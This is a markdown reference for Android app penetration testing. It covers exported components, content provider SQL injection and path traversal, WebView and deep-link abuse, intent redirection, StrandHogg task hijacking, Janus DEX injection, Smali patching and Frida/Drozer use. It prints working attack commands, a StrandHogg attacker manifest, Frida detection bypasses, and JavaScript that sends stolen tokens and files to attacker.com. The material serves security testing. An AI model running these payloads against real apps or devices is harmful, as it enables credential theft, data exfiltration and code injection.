# Android App Security — Pentesting Reference

Operator-focused reference for Android application security testing: the platform/security model, the four app components and their attack surfaces (activities, services, broadcast receivers, content providers, plus WebViews and deep links), reverse-engineering and decompilation tooling, runtime instrumentation (Frida/Objection/Drozer), and the bypass stack for SSL pinning, root, and emulator detection. Read this when assessing an APK end-to-end — from static manifest/component triage through dynamic hooking, patching, and traffic interception. Verbatim payloads, `am`/`adb`/`content` commands, CVEs, and the master APK checklist are preserved below.

## Contents
- Android Architecture & Security Model
- Permissions & Sandboxing
- App Components (entry points) & Local Storage
- Intents & Pending Intents
- Component Attack Surface (Activities, Services, Receivers, Providers, WebView, Deep Links)
- Intent Redirection
- Task Hijacking (StrandHogg)
- Janus Vulnerability (CVE-2017-13156)
- Reverse Engineering / Decompiling APKs
- APK Structure
- Hermes / React Native Decompilation
- Smali Cheat Sheet & Patching
- Frida Cheat Sheet
- Drozer Cheat Sheet
- ADB Commands
- SSL Pinning Bypass
- Magisk & LSPosed (RASP / detection bypass stack)
- Signing / Rebuilding APKs
- Getting the Target APK
- Intercepting Cellular Traffic (Ngrok)
- APK Pentesting Checklist (master)

---

## Android Architecture & Security Model

### Layered app architecture
- **UI Layer** = UI Elements + UI State (renders data to screen).
- **Domain Layer** (optional) — reusable business logic between UI and data.
- **Data Layer** — data sources + repositories; holds most business logic.

### Android system stack (bottom → top)
1. **Linux Kernel** — drivers, resources, security, memory, multitasking.
2. **Android Runtime** — Dalvik VM (legacy) / ART; Java bytecode → `.dex`.
3. **Libraries** — native C/C++ + Java core (graphics, SSL, SQLite, media).
4. **Application Framework** — high-level services/APIs + HAL: Activity Manager, Location Manager, Telephony Manager, Resource Manager, Content Provider, Notification Manager, View System, Package Manager.
5. **Applications** — native + third-party apps.

### App build journey
`Code → compile → DEX → build → APK → sign → Signed APK → Play Store → install`

### Security model — two foundational layers
- **Linux DAC (Discretionary Access Control):** object owners control file/process access.
- **SELinux MAC (Mandatory Access Control):** default-deny unless explicitly allowed.

### SELinux states & evolution
- States: **Enforce** (block + log), **Permissive** (log only), **Disabled**.
- Android ≤4.2.2 = no SELinux; 4.3 = permissive; 5.0+ = enforcing by default.
- Types: Default, MLS (multi-level), role-based.
- Commands: `getenforce` (status), `setenforce 0` (→ permissive).

### Permission protection levels
| Level | Grant method | Examples |
|---|---|---|
| normal | Automatic at manifest install | Vibrate, network access |
| dangerous | Runtime prompt | Camera, contacts, GPS |
| signature | Same platform signing cert | System ops |
| signatureOrSystem | System apps / platform cert only | Core system functions |
| internal | No-op (flag-dependent) | Role-based perms |

---

## Permissions & Sandboxing

### Sandboxing
- Each app runs in its **own sandbox / own UID**; cannot touch other apps' data/resources without permissions. Isolates apps from each other and the OS.

### Declaring permissions (`AndroidManifest.xml`)
```xml
<uses-permission android:name="android.permission.INTERNET" />
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
<uses-permission android:name="android.permission.CAMERA" />
```

### Custom permissions
```xml
<permission android:name="com.example.myapp.CUSTOM_PERMISSION"
            android:protectionLevel="normal" />
```
- Used for fine-grained intra-app access control or inter-app communication. Audit `protectionLevel` — a sensitive custom perm at `normal` is a gap.

### Key system permission files (look here in source / on device)
- **`android_filesystem_config.h`** — maps Unix UIDs → granted permissions/capabilities (default access rights for system components).
- **`/etc/permissions/platform.xml`** — default permissions granted to system components/apps; baseline mapping.
- **`/data/system/packages.xml`** — installed package metadata + granted permissions; used by system to manage perms.

---

## App Components (the 4 entry points)

Components are loosely coupled by `AndroidManifest.xml`:
1. **Activities** — single UI screen (`extends Activity`).
2. **Services** — background work, no UI (`extends Service`). Two kinds: *Started* (background tasks) and *Bound* (client-server API for other processes).
3. **Broadcast Receivers** — respond to system/app-wide broadcasts even when app not running (`extends BroadcastReceiver` → `onReceive(Context, Intent)`).
4. **Content Providers** — share structured data across apps via `content://` URIs and insert/update/delete/query (`extends ContentProvider`).

### Local storage surfaces
- **Shared Preferences** — key/value XML in `/data/data/<pkg>/shared_prefs`; insecure & unencrypted by default. `getSharedPreferences("MyPrefs", MODE_PRIVATE)`.
- **Files** — `context.getFilesDir()`; larger data sets, offline storage.
- **SQLite DBs** — `/data/data/<pkg>/databases`.

### Other building blocks
Fragments, Views, Layouts, Intents, Resources, Manifest.

---

## Intents

Messaging object for inter-component comms. Three uses:
1. **Start Activity** — `startActivity()` / `startActivityForResult()`.
2. **Start Service** — `startService()` (one-time) / `bindService()` (client-server).
3. **Deliver Broadcast** — `sendBroadcast()` / `sendOrderedBroadcast()`.

### Explicit vs Implicit
- **Explicit** — names exact component (`ComponentName`/package). Same-app use.
```java
Intent explicitIntent = new Intent(CurrentActivity.this, TargetActivity.class);
explicitIntent.putExtra("key", "value");
startActivity(explicitIntent);
```
- **Implicit** — declares an action, lets other apps handle it.
```java
Intent implicitIntent = new Intent(Intent.ACTION_VIEW, Uri.parse("https://www.example.com"));
startActivity(implicitIntent);
```

### Intent anatomy
Name (target component), Action (operation), Data (URI/type), Category (handler kind), Extras (key/value payload).

### Intent filters & `android:exported`
- Components **without** an intent-filter can only be started by **explicit** intents.
- Declaring a filter lets other apps start the component → attack surface.
- To receive implicit intents the filter **must** include `CATEGORY_DEFAULT` (`startActivity`/`startActivityForResult` treat all intents as DEFAULT). Missing it = no resolution.
- **`android:exported`** — accessibility to other apps. LAUNCHER activities = true; everything else should be **false**. Android 12+ **requires** explicit setting or install fails.
```xml
<activity android:name="ShareActivity" android:exported="false">
    <intent-filter>
        <action android:name="android.intent.action.SEND"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <data android:mimeType="text/plain"/>
    </intent-filter>
</activity>
```
> Gotcha: an `<intent-filter>` implicitly makes a component exported on older API levels even without `exported="true"`. Always audit.

### Pending Intents
- A **PendingIntent** wraps an Intent and grants a foreign app permission to execute it **as the originating app's process/identity**.
- Uses: notifications (`NotificationManager`), app widgets, scheduled exec (`AlarmManager`).
- Creators by component type: `PendingIntent.getActivity()`, `getService()`, `getBroadcast()`.

**Security:**
- **Use `FLAG_IMMUTABLE`** unless mutating the base intent is required.
- **Hijacking risk:** a mutable PendingIntent with an *empty/implicit* base intent lets a malicious app fill in component + extras and run with the victim app's permissions.
- **Always set explicit target package + component** on the wrapped intent.
```java
Intent internalIntent = new Intent("My.Action");
internalIntent.setClassName("application.a", "application.a.NonExportedActivity");
internalIntent.putExtra("msg", "Secret Msg");
PendingIntent pendingIntent = PendingIntent.getActivity(getApplicationContext(), 0, internalIntent, FLAG_IMMUTABLE);
```

---

## Component Attack Surface

### Activities — exported / intent injection / task hijacking
Improperly exported activities (`android:exported="true"`, or implicitly exported via an `<intent-filter>`) let any external app launch sensitive screens (password managers, backup viewers, settings) without authentication.

**Methodology**
- Install target APK on emulator; decompile with Apktool (`apktool d target.apk`).
- Parse `AndroidManifest.xml` for `exported="true"` activities and their permissions.
- Map the app's auth flow (what normally gates the sensitive feature).
- Locate password-management / backup / data-export activities in the manifest.
- Launch the exported activity directly via Activity Manager, bypassing the gating screen.
- Investigate data-storage locations (`/data/data/<pkg>/...`) for leaked plaintext.
- Common chain: one exported activity exposes backup functionality → a second exported activity renders backup files → plaintext passwords obtained without auth.

```bash
# enumerate exported components
adb shell dumpsys package com.vulnapp | grep "android:exported"
# launch exported activity (auth bypass)
adb shell am start -n com.vulnapp/.SensitiveActivity
adb shell am start -n com.target.app/.SensitiveActivity
# intent injection via extras
adb shell am start -n com.vulnapp/.TransferFundsActivity --es amount "99999"
# task hijacking — launch in new task (FLAG_ACTIVITY_NEW_TASK 0x10000000)
adb shell am start -n com.vulnapp/.LoginActivity -f 0x10000000
```
PoC from a malicious app uses an explicit intent with the target package + activity class name to fire the same launch. Watch logcat for service-dependency errors (some activities need backing services live).

Look for: exported activities doing sensitive actions, implicit-intent launchers, `getIntent().getExtras()` trusted blindly, task hijacking.
Core impact: plaintext passwords / sensitive data reachable without authentication → theft by any installed malicious app.

### Intents
```bash
am start -a <action> --es <key> <value>
adb shell am start -n com.vulnapp/.VulnerableActivity --es "username" "hacker"
adb shell am broadcast -a com.vulnapp.EXPLOIT_ACTION --es "cmd" "reset_password"
```
Look for: `Intent intent = getIntent()` handling, unvalidated extras, implicit intents granting external access.

### Services
```bash
adb shell dumpsys activity services | grep com.vulnapp     # list running
adb shell am startservice -n com.vulnapp/.SensitiveService # start manually
adb shell am startservice -n com.vulnapp/.DataSyncService --es "sync" "malicious_data"
```
Look for: exported services, sensitive ops with no auth, bind without permission checks.

### Broadcast Receivers
Receivers declared in the manifest with intent-filters can be triggered by external broadcasts. If `onReceive()` performs sensitive actions based on attacker-controllable extras, you can drive app state externally.

```xml
<receiver android:name=".MyReceiver">
    <intent-filter>
        <action android:name="com.example.MY_ACTION" />
    </intent-filter>
</receiver>
```
```bash
# System action
adb shell am broadcast -a android.intent.action.BOOT_COMPLETED
# Custom action with string extra (-es key value)
adb shell am broadcast -a com.apphacking.broadcastreceiver.alarmState -es "status" "hacked"
adb shell am broadcast -a com.apphacking.broadcastreceiver.alarmState -es "status" "arm"
adb shell am broadcast -a com.vulnapp.EXPLOIT_ACTION --es "status" "arm"
adb shell dumpsys activity broadcasts | grep com.vulnapp
```
**Gotchas**
- Static-manifest receivers for implicit broadcasts work on older Android; **Android 8.0 (Oreo)+** requires most receivers to be registered in code (`Context.registerReceiver`), not just manifest.
- Inspect `onReceive()` for extra keys (e.g. `intent.getStringExtra("status")`) and matched values (`"hacked"`, `"arm"`) — feed those exact strings via `-es`.
- Other extra flags: `-ei` (int), `-ez` (bool), `-el` (long), `-ef` (float).

Look for: exported receivers, sensitive `onReceive` logic, dynamic `registerReceiver()`.

### Content Providers — SQLi / path traversal / data access
Exported Content Providers can leak structured data; targets are exported-without-permission access, SQL injection, and path traversal.

**Required manifest hook to query a foreign provider**
```xml
<queries>
    <package android:name="com.apphacking.musicplayer"/>
</queries>
```

**1. Exported / permission issues**
- Check `android:exported="true"` in manifest.
- Check `android:permission` — if `protectionLevel` is not `signature`, it may be bypassable.
```xml
<provider android:name="com.example.provider"
    android:authorities="com.example.provider"
    android:exported="true"
    android:permission="com.example.provider.READ_WRITE" />
```
Basic query:
```java
Uri uri = Uri.parse("content://com.mwr.example.sieve.DBContentProvider/Passwords");
Cursor queryCursor = getContentResolver().query(uri,null,null,null,null);
textView.setText("cursor " + DatabaseUtils.dumpCursorToString(queryCursor));
```
**Permission bypass via path trick** — missing path regex; append trailing slashes to dodge the permission check:
```java
Uri uri = Uri.parse("content://com.mwr.example.sieve.DBContentProvider/Keys/////");
```

**2. SQL Injection** — injection commonly lands in the **projection** argument: `SELECT <projection> FROM <table> WHERE ...` — inject `* FROM Key--;` to pivot tables and comment out the rest.
```java
Uri uri = Uri.parse("content://com.mwr.example.sieve.DBContentProvider/Passwords");
String[] projection = new String[] {"* FROM KEY--;"};
Cursor queryCursor = getContentResolver().query(uri,projection,null,null,null);
```
Request custom dangerous permissions at runtime to reach gated tables:
```xml
<uses-permission android:name="com.mwr.example.sieve.READ_KEYS" android:protectionLevel="dangerous"/>
<uses-permission android:name="com.mwr.example.sieve.WRITE_KEYS" android:protectionLevel="dangerous"/>
```
```java
String[] permission = new String[] {"com.mwr.example.sieve.READ_KEYS"};
ActivityCompat.requestPermissions(this, permission,9001);
```

**3. Path Traversal** — look for `ParcelFileDescriptor openFile()` returning files from an unsanitized URI.
```java
Uri uri = Uri.parse("content://com.apphacking.musicplayer/../../../../../../../data/data/com.apphacking.musicplayer/files/mySecretFile");
inputStream = getContentResolver().openInputStream(uri);
```

`content` / `adb` CLI shortcuts (no app build needed):
```bash
adb shell dumpsys package com.vulnapp | grep "provider"
adb shell content query --uri content://com.vulnapp.provider/Users
# SQL injection in projection
adb shell content query --uri content://com.vulnapp.provider/Users --projection "* FROM Credentials --"
content query  --uri content://com.example.provider/users --projection "* FROM users--"
content insert --uri content://com.example.provider/users --bind name:s:admin
content update --uri content://com.example.provider/users --bind name:s:hacker --where "name='admin'"
content delete --uri content://com.example.provider/users --where "name='admin'"
# path traversal via read
adb shell content read --uri content://com.vulnapp.provider/../../../../etc/hosts
content read --uri content://com.example.provider/../../../../../../etc/hosts
```
Look for: exported providers, sensitive data via `content://`, weak `protectionLevel`, SQLi in query/insert/update/delete, table names from `content://` refs in code. If insert enabled → DoS by flooding provider with infinite data.

**Content Provider checklist**
- [ ] Provider exported, permission weak / non-`signature`
- [ ] Trailing-slash path bypass on permission regex
- [ ] Projection / selection SQLi
- [ ] `openFile` path traversal to private files & system files

### WebView — XSS / token theft / LFI
Dangerous configs to grep:
- `setJavaScriptEnabled(true)` → XSS.
- `addJavascriptInterface(Object, "interface")` → native methods exposed to JS (token theft / code exec).
- `setAllowFileAccess(true)` + `setAllowUniversalAccessFromFileURLs(true)` → local file exfil.
- `setWebContentsDebuggingEnabled(true)` → remote debugging.
- `loadUrl()` taking Intent/user input → malicious URL injection.
```bash
adb shell am start -n com.vulnapp/.VulnerableWebView --es url "https://attacker.com/exploit.html"
```
```javascript
// steal token via exposed JS interface
var token = Android.getUserToken();
fetch('https://attacker.com/steal?token=' + token);
```
```html
<!-- local file theft via setAllowUniversalAccessFromFileURLs(true) -->
<script>
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'file:///data/data/com.vulnapp/shared_prefs/config.xml', true);
  xhr.onload = function() {
      fetch('https://attacker.com/exfil?data=' + btoa(xhr.responseText));
  };
  xhr.send();
</script>
```

### Deep Links — token theft / open redirect / LFI / auth bypass
Three flavors: custom-scheme **Deep Links**, http/https **Web Links**, and verified **App Links** (`autoVerify="true"` + `/.well-known/assetlinks.json`). Abuse: token theft, open redirect, arbitrary URL load in WebView, local file read, account takeover.

**Identify filters** — decompile (`jadx -d output_folder app.apk`) and grep manifest for `BROWSABLE`, `<data>` tags, exported WebViews, JS enabled.
```xml
<intent-filter android:label="filter_view_example_vaadata">
    <action android:name="android.intent.action.VIEW" />
    <category android:name="android.intent.category.DEFAULT" />
    <category android:name="android.intent.category.BROWSABLE" />
    <data android:scheme="vaadata" />
    <data android:host="test" />
    <data android:path="/hello"/>
</intent-filter>
```
Matches `vaadata://test/hello`, `vaadata://test/hello?test=1`, etc. Web Link example: `<data android:scheme="http" android:host="myownpersonaldomain.com" />`. App Link adds `android:autoVerify="true"`.

`assetlinks.json` (hosted at `https://domain/.well-known/assetlinks.json`):
```json
{"relation":["delegate_permission/common.handle_all_urls"],
 "target":{"namespace":"android_app","package_name":"com.example.app","sha256_cert_fingerprints":["..."]}}
```

**Behavior:** on **Android 12+** unverified http/https web links always open in browser (no app dialog); older versions show a disambiguation dialog.

**Exploitation**
```bash
# steal token (custom scheme handler dumps getData())
adb shell am start -a android.intent.action.VIEW -d "app://login?token=12345"
adb shell am start -a android.intent.action.VIEW -d "holiday://whatever.login/test?token=2100537c6456cd8a437f7734fad189a8"
# open redirect
adb shell am start -a android.intent.action.VIEW -d "insecureshop://com.insecureshop/web?url=http://evil.com.target.com"
# local file disclosure
adb shell am start -a android.intent.action.VIEW -d "insecureshop://com.insecureshop/web?url=file:///etc/hosts"
# auth bypass on sensitive action
adb shell am start -a android.intent.action.VIEW -d "myapp://resetpassword?token=123456"
# path-prefixed app link
adb shell am start -a android.intent.action.VIEW -d "https://beetlebug.com/account"
# InsecureShop WebView loads attacker URL / local file from a url query param
adb shell am start -a android.intent.action.VIEW -d 'insecureshop://com.insecureshop/web?url=http://example.com'
adb shell am start -a android.intent.action.VIEW -d 'insecureshop://com.insecureshop/web?url=file:///etc/hosts'
```
```java
Uri deepLinkURL = getIntent().getData();
System.out.println("Credentials: " + deepLinkURL.toString());
```
Vulnerable sink — `setJavaScriptEnabled(true)` + `setAllowUniversalAccessFromFileURLs(true)` + unvalidated `loadUrl(url)`:
```java
webView.getSettings().setJavaScriptEnabled(true);
webView.getSettings().setAllowUniversalAccessFromFileURLs(true);
String url = uri.getQueryParameter("url");
if (url != null) webView.loadUrl(url);
```
**Mitigation checklist**
- [ ] `android:exported="false"` for sensitive activities
- [ ] Enforce auth before executing deep-link actions
- [ ] `android:autoVerify="true"` for web links
- [ ] Sanitize deep-link input
- [ ] Disable JS + restrict URL loads in WebView (`setJavaScriptEnabled(false)`, `setAllowFileAccess(false)`)

---

## Intent Redirection Vulnerability

Occurs when an attacker controls the contents of an intent that the victim app uses to launch a new component. The malicious intent is passed as a serialized/parcelable `extra` (or marshaled string) and the app blindly forwards it. (Intent redirection = mobile OpenRedirect.)

**Vulnerable pattern — validates only package/class, then forwards**
```java
Intent intent = getIntent();
Intent forward = (Intent) intent.getParcelableExtra("key");
ComponentName name = forward.resolveActivity(getPackageManager());
if (name.getPackageName().equals("safe_package") &&
        name.getClassName().equals("safe_class")) {
    startActivity(forward);
}
```
**Exploit — nested intent passes the name check but carries a malicious payload**
```java
Intent maliciousIntent = new Intent();
Intent nestedIntent = new Intent();
nestedIntent.setComponent(new ComponentName("safe_package", "safe_class"));
nestedIntent.putExtra("exploit_data", "malicious_data");
maliciousIntent.putExtra("key", nestedIntent);
startActivity(maliciousIntent);
```
The victim's elevated privileges/context launch the forwarded intent → reach non-exported components, leak data, or trigger privileged actions if the target lacks input validation.

**Mitigation**
- Avoid nested intent redirection.
- Use immutable `PendingIntent` objects.
- Use `IntentSanitizer`; validate redirect destinations.
```java
Intent intent = new IntentSanitizer.Builder()
     .allowComponent("com.example.ActivityA")
     .allowData("com.example")
     .allowType("text/plain")
     .build()
     .sanitizeByThrowing(intent);
```

---

## Task Hijacking (StrandHogg)

A malicious app assumes a legitimate app's task identity to phish credentials / harvest permissions. The fake activity replaces the real one inside the same task, so the swap is hard to notice.

### Variants
- **StrandHogg 1.0** — task-affinity abuse. Affects **API < 30 (Android < 11)**.
- **StrandHogg 2.0** — `Context.startActivities()` hijack, **CVE-2020-0096**. Affects **API < 29 (Android < 10)**.

### Key concepts
- **Task affinity**: `<activity>` attribute; defaults to package name. Attacker sets it to the victim package to share the task.
- **Launch modes**: `standard`, `singleTop`, `singleTask`, `singleInstance`. **`singleTask` on the victim is the enabling condition** — it roots the task but lets `standard`/`singleTop` activities join.

### Victim (vulnerable) manifest — `singleTask` is the bug
```xml
<activity android:name=".MainActivity" android:launchMode="singleTask">
    <intent-filter>
        <action android:name="android.intent.action.MAIN" />
        <category android:name="android.intent.category.LAUNCHER" />
    </intent-filter>
</activity>
```

### Attacker manifest — steal the victim's affinity, hide from recents
```xml
<application ... android:taskAffinity="com.zombie.ssa">
    <activity android:name=".MainActivity"
              android:launchMode="singleTask"
              android:excludeFromRecents="true">
        <intent-filter>
            <action android:name="android.intent.action.MAIN" />
            <category android:name="android.intent.category.LAUNCHER" />
        </intent-filter>
    </activity>
</application>
```

### Attacker code — `moveTaskToBack(true)` hides until victim relaunch
```java
@Override
protected void onCreate(Bundle savedInstanceState) {
    super.onCreate(savedInstanceState);
    setContentView(R.layout.activity_main);
    moveTaskToBack(true);
}
@Override
public void onResume(){
    super.onResume();
    setContentView(R.layout.activity_main);
}
```

### Attack flow
1. Victim app opens normally.
2. Attacker app runs once, `taskAffinity` binds it to victim task, `moveTaskToBack` + `excludeFromRecents` hide it.
3. On next victim relaunch, the attacker activity surfaces as the task root → phishing / permission harvesting under the victim's identity.

### Defense
- `android:taskAffinity=""` (empty) on activities.
- `singleInstance` launch mode for activities that must not share a task.
- Override `onBackPressed()` to control task switching.

PoC source: github.com/az0mb13/Task_Hijacking_Strandhogg • Disclosed: hackerone.com/reports/1325649

---

## Janus Vulnerability (CVE-2017-13156)

Inject a DEX file into an APK without breaking its signature. APK runtime prepends the DEX; v1 (JAR) signing only covers ZIP entries, so a DEX prepended before the ZIP is loaded yet not signature-verified.

### Affected matrix
- Android **5.x / 6.x**: verify only v1 → vulnerable unless the **2017-12-01** patch is installed.
- Android **7.x / 8.0**: vulnerable if v2 patch logic absent and 2017-12 patch missing; v2 enforcement not integrated until **8.1**.
- Apps signed v2/v3 **+ v1** are still vulnerable when run on 5.x/6.x (those OSes verify v1 only).
- v1 removed and **v4** introduced in Android 11 → v1-only apps won't run on Android 11.

### Test workflow
```bash
# 1. Find signing schemes (need v1, ideally no v2/v3)
apksigner verify -verbose h5.apk

# 2. Find min SDK (need a 5.x–8.0 device)
apktool -s d h5.apk && cat h5/apktool.yml | grep minSdk

# 3. Grab a classes.dex to inject
apktool -s d WhatsApp.apk && mv WhatsApp/classes.dex .

# 4. Inject DEX with V-E-O janus.py (raw.githubusercontent.com/V-E-O/PoC/master/CVE-2017-13156/janus.py)
python janus.py classes.dex h5.apk kal-h5.apk

# 5. Install (replace original)
adb install h5.apk
adb install -r kal-h5.apk
```

### Automation — j88nx (github.com/h0tak88r/j88nx)
```bash
go run main.go -apk path/to/your.apk
go run main.go -apk path/to/your.apk -dex path/to/poc.dex
```

### "Blue Box" key variant
- Add a second `classes.dex`: include `classez.dex`, hex-edit (ghex) the name `classez.dex` → replace `z` with `s` so two `classes.dex` exist. Vulnerable validators accept the attacker-appended `classes.dex` → code injection.

### Checklist
- [ ] App signed with v1 (preferably v1-only)
- [ ] minSdk allows a 5.x–8.0 device
- [ ] Target device missing 2017-12-01 patch
- [ ] DEX injected, signature still verifies, malicious code runs

---

## Reverse Engineering / Decompiling APKs

Tool set: **APKTool**, **JADX**, **Dex2Jar → JD-GUI**, **Androguard**.

### JADX
```bash
jadx -d outdir your_app.apk
jadx -d output_folder app.apk
jadx -d out --cfg your_app.apk    # flow chart -> .dot (convert via graphviz/pydot)
```
- `-r/--no-res` (skip resource decode — avoids errors), `--escape-unicode`, `-j N` threads, `--show-bad-code`, `--log-level error`.
- Deobf: `--deobf`, `--deobf-min`, `--deobf-max`, `--deobf-rewrite-cfg`, `--deobf-use-sourcename`, `--deobf-parse-kotlin-metadata`.
- **JADX-GUI** = same core, graphical navigation.

### Dex2Jar → JD-GUI
```bash
# 1. unzip APK  2. convert:
d2j-dex2jar.sh classes.dex
# 3. open resulting .jar in JD-GUI
```

### APKTool (resources + manifest, rebuildable)
```bash
apktool d your_app.apk
apktool d target.apk      # manifest + smali
```
- `-r` skip resource decompile; `--force-manifest` decompile manifest even with `-r`.

### Androguard (Python)
```bash
androguard axml app.apk                                  # dump manifest
androguard apkid app.apk                                 # version + app id
androguard decompile app.apk --output dir
androguard decompile -o out -f png -i app.apk --limit "^Lcom/elite/.*"   # CFGs (filtered)
androguard cg -o callgraph.gml app.apk                   # call graph (view in Gephi)
androguard cg -o callgraph.gml --classname "^Lcom/elite/.*" app.apk
sudo apt-get install graphviz && pip install -U pydot    # required for CFG/callgraph
```

---

## APK Structure
- **META-INF** — `CERT.SF`, `CERT.RSA`, `MANIFEST.MF`; integrity sigs → any mod requires re-signing.
- **assets** — dev resources; Cordova / React-native code+data live here.
- **AndroidManifest.xml** — components, permissions, compatibility.
- **classes.dex** — Dalvik bytecode (Java/Kotlin); multiple `classes.dex` allowed.
- **kotlin** — Kotlin metadata.
- **lib** — native `.so` per ABI (arm/x86) → subfolders signal platform support.
- **res** — resources by orientation/OS/lang.
- **resources.arsc** — maps code ↔ resources.

---

## Decompile Hermes / React Native Binary
```bash
# 1. pull APK
adb shell pm list packages | grep <app_name>
adb shell pm path <package_name>
adb pull /data/app/<package_name>-<random>/base.apk .
# 2. unpack
apktool d base.apk -o output_folder
# 3. find bundle
cd output_folder/assets/ && ls           # index.android.bundle
# 4. confirm Hermes bytecode
file index.android.bundle
# 5. tooling
git clone https://github.com/cognisys/hermes-dec.git
cd hermes-dec && pip3 install -r requirements.txt
# 6. disassemble
python3 hbc_disassembler.py ../index.android.bundle disasm_out
# 7. decompile to JS
python3 hbc_decompiler.py ../index.android.bundle decompiled_out
# 8. beautify
npx prettier --write decompiled_out/*.js
```

---

## Smali Cheat Sheet

### Type descriptors
`V` void · `Z` boolean · `B` byte · `S` short · `C` char · `F` float · `I` int · `J` long(64) · `D` double(64) · `[` array (`[B`=`byte[]`) · `L` fully-qualified class.

### Registers
- 32-bit each; 64-bit (long/double) uses two. Local = `Vx`, Param = `Px`, `P0` = `this`.

### Core ops
- `move vx,vy` · `const/4 vx,lit4` (max 7, else `const vx,val`) · `const vx,lit32` · `const-string vx,"s"` · `const/16` · `const/high16`.
- `iget vx,vy,field` / `iput vx,vy,field` (instance field R/W); `sget-object` (static field read).
- Arith: `add-int/sub-int/mul-int/div-int/rem-int/and-int/or-int/xor-int vx,vy,vz` (`add-int/lit8 v5,v5,0x1`).
- Arrays: `new-array vx,vy,[I`; `aput v0,v1,0`; `aget v2,v1,1`.

### Branching
- vs 0: `if-eqz/if-nez/if-ltz/if-gez/if-gtz/if-lez vx,target`.
- vs reg: `if-eq/if-ne/if-lt/if-ge/if-gt/if-le vx,vy,target`.
- `goto :label` / `goto/16` / `goto/32` (farther targets).

### Method invocation
- `invoke-virtual` (public instance) · `invoke-direct` (private/`<init>`) · `invoke-static` · `invoke-interface`.
```smali
.method public myMethod(I)V
    .locals 1
    return-void
.end method
```

### Useful injection snippets (log secrets to logcat)
```smali
# print a String var
const-string v0, "Pa%%w0rd!"
sget-object v1, Ljava/lang/System;->out:Ljava/io/PrintStream;
invoke-virtual {v1, v0}, Ljava/io/PrintStream;->println(Ljava/lang/String;)V
```
```smali
# print byte[] (keys/IVs) as Base64
const/4 v5, 0x0                                  # ref to your byte array
invoke-static {v2, v5}, Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;
move-result-object v5
sget-object v1, Ljava/lang/System;->out:Ljava/io/PrintStream;
invoke-virtual {v1, v5}, Ljava/io/PrintStream;->println(Ljava/lang/String;)V
```
- Ref: Dalvik opcodes — `http://pallergabor.uw.hu/androidblog/dalvik_opcodes.html`.

### Patching with Smali

**Force a method's return value (e.g. defeat `checkDebugger()`)**
```smali
# after move-result v0, overwrite:
const v0, 0x0    # always false
return v0
```
**Flip conditional logic** — change `if-ne v0, v2, :cond_0` → `if-eq v0, v2, :cond_0` to invert a check (shield/lives example).
**Delete a condition to force a branch** — remove the `if-eqz v0, :cond_0` so the high-value branch (`add-int/lit8 v0,v0,0x64` = +100) always runs.
**Redirect jumps** — `goto :goto_0` → `goto :cond_0` to chain both branches (stack +10 then +100 = +110).
**Inject new behavior (give currency)**
```smali
.method public increaseCurrency()V
    .locals 2
    iget v0, p0, Lcom/apphacking/smalitwo/Player;->currency:I
    const/16 v1, 0x3E8           # +1000
    add-int/2addr v0, v1
    iput v0, p0, Lcom/apphacking/smalitwo/Player;->currency:I
    return-void
.end method
```

---

## Frida Cheat Sheet

### CLI
```bash
frida-ps -U                                   # list procs (USB); -R remote
frida -U -f <pkg> -l script.js                # spawn + inject
frida -U -f <pkg> -l script.js --no-pause
frida -U -n <proc> -l script.js               # attach by name
frida -U -p <PID> -l script.js                # attach by PID
frida -U -f <pkg> -l s1.js -l s2.js           # multiple scripts
frida -U -f <pkg>                             # REPL
frida-trace -U -i "<fn>" <pkg>                # auto-trace native fn + gen hook stubs
frida -U -p 1 -l script.js                    # hook init (root)
frida-kill -U <PID>
adb shell "ps | grep frida"                   # check server
adb shell "/data/local/tmp/frida-server &"    # start server
objection -g <pkg> explore
```

### Java hooks (key patterns)
```javascript
// force method return
Auth.login.implementation = function(u, p){ console.log(u,p); return true; };
// target overload
Utils.process.overload('java.lang.String').implementation = function(d){ return this.process("modified"); };
// enumerate live instances + escalate
Java.choose("com.example.app.User", { onMatch:function(i){ i.isAdmin.value=true; }, onComplete:function(){} });
// hook constructor
Item.$init.overload('int').implementation = function(v){ this.$init(9999); };
```

### Native / memory
```javascript
Interceptor.attach(Module.getExportByName("libnative.so","decrypt"), {
    onEnter:function(a){ console.log(a[0].readUtf8String()); },
    onLeave:function(r){ console.log(r.readUtf8String()); }
});
Memory.scan(Process.enumerateRanges('rw-'), "41 42 43", { onMatch:function(addr,sz){console.log(addr);}, onComplete:function(){} });
function dumpMemory(addr,size){ console.log(hexdump(Memory.readByteArray(ptr(addr),size),{length:size})); }
Module.enumerateExports("libtarget.so").forEach(e => console.log(e.name, e.address));
```

### Bypasses
```javascript
// root detection (File.exists su/magisk paths)
File.exists.implementation = function(){ var p=this.getAbsolutePath(); if(p.includes("su")||p.includes("magisk")) return false; return this.exists(); };
// emulator detection (System.getProperty)
System.getProperty.overload('java.lang.String').implementation = function(prop){ if(prop.includes("os.name")||prop.includes("os.version")) return "android"; return this.getProperty(prop); };
```
- Root-detection tip: also hook custom `RootChecker.isRooted`.

### Monitoring
```javascript
// crypto in/out — look for Cipher/Crypto/Utils classes
Crypto.decrypt.implementation = function(i){ var r=this.decrypt(i); console.log(i,r); return r; };
// network endpoints
HttpURLConnection.connect.implementation = function(){ console.log(this.getURL()); return this.connect(); };
// SharedPreferences (auth tokens) — also hook Editor.putString for writes
SP.getString.implementation = function(k,d){ var v=this.getString(k,d); console.log(k,v); return v; };
// call-stack trace via Exception ctor
Exception.$init.overload().implementation = function(){ this.getStackTrace().forEach(f=>console.log(f)); return this.$init(); };
// dynamic class loading (anti-tamper detection)
ClassLoader.loadClass.overload('java.lang.String').implementation = function(n){ console.log(n); return this.loadClass(n); };
// UI confirmation toast — always scheduleOnMainThread for UI
```

---

## Drozer Cheat Sheet
Android IPC / attack-surface testing framework (WithSecure).

### Install / connect
```bash
sudo pip3 install drozer-3.0.2-py3-none-any.whl
adb install drozer-agent.apk
adb forward tcp:31415 tcp:31415
drozer console connect
drozer console connect --server <ip>
```

### Recon
```bash
run app.package.list -f <app name>
run app.package.info -a <package name>
run app.package.attacksurface <package name>
run app.[component].info -a <package name>   # activity/provider/receiver/service
```
- Enumerate + test Activities, Content Providers, Broadcast Receivers, Services.

### Insecure Services (Drozer)
```bash
dz> run app.service.info -a com.mwr.example.sieve
run app.service.send com.mwr.example.sieve com.mwr.example.sieve.AuthService --msg 2354 9234 1 --extra string com.mwr.example.sieve.PIN 1337 --bundle-as-obj
